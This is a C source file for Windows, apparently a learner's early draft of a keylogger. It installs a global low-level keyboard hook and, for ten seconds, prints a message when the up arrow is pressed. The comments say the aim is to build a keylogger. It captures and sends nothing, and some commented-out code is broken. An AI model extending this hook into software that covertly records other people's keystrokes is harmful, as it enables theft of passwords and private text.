#include <Windows.h>
#include <stdio.h>

#define WM_KEYDOWN      0x0100
#define WM_KEYUP        0x0101
#define MONITOR_TIME    10000

HHOOK g_hKeyboardHook = NULL;

/*
LRESULT CALLBACK WindowProc(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam)
{
    wchar_t msg[32];
    switch (uMsg)
    {
    case WM_SYSKEYDOWN:
        printf(msg, L"WM_SYSKEYDOWN: 0x%x\n", wParam);
        OutputDebugString(msg);
        break;

    case WM_SYSCHAR:
        printf(msg, L"WM_SYSCHAR: %c\n", (wchar_t)wParam);
        OutputDebugString(msg);
        break;

    case WM_SYSKEYUP:
        printf(msg, L"WM_SYSKEYUP: 0x%x\n", wParam);
        OutputDebugString(msg);
        break;

    case WM_KEYDOWN:
        printf(msg, L"WM_KEYDOWN: 0x%x\n", wParam);
        OutputDebugString(msg);
        break;

    case WM_KEYUP:
        printf(msg, L"WM_KEYUP: 0x%x\n", wParam);
        OutputDebugString(msg);
        break;

    case WM_CHAR:
        printf(msg, L"WM_CHAR: %c\n", (wchar_t)wParam);
        OutputDebugString(msg);
        break;

    }
    return DefWindowProc(m_hwnd, uMsg, wParam, lParam);
}
*/

LRESULT HookCallback(int nCode, WPARAM wParam, LPARAM lParam) {
    if (wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT *pKeyboardParam = (KBDLLHOOKSTRUCT*)lParam;
        if (pKeyboardParam->vkCode == VK_UP) {
            printf("[ # ] UP ARROW key pressed \n");
        }
    }

    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

// void KeyboardLogger(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam) {
BOOL KeyboardLogger() {
    MSG Msg = { 0 };

    g_hKeyboardHook = SetWindowsHookExW(
        WH_KEYBOARD_LL,
        (HOOKPROC)HookCallback,
        NULL,
        NULL
    );

    if (!g_hKeyboardHook) {
        printf("[!] SetWindowsHookExW Failed With Error: %d \n", GetLastError());
        return FALSE;
    }

    while (GetMessageW(&Msg, NULL, NULL, NULL)) {
        TranslateMessage(&Msg);
        DispatchMessage(&Msg);
    }

    return TRUE;
}



int main(void) {

    HANDLE hThread      = NULL;
    DWORD dwThreadId    = NULL;

     hThread = CreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)KeyboardLogger, NULL, NULL, &dwThreadId);
    
    if (hThread) {
        printf("Capturing key strokes on the following thread: %d\n", dwThreadId);
        WaitForSingleObject(hThread, MONITOR_TIME);
    }
    
    /*
    What I think I need to do to create a keylogger.

    1. We obviously need to to have while loop to continuously look out for keystrokes.
    2. How do we 'hook' into the keyboard?
    */
    // MSG is a structure that contains info from a thread's message queue.
    //MSG msg;
    /*
    while ( GetMessage(&msg, NULL, 0, 0) ) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }*/

    return 0;
}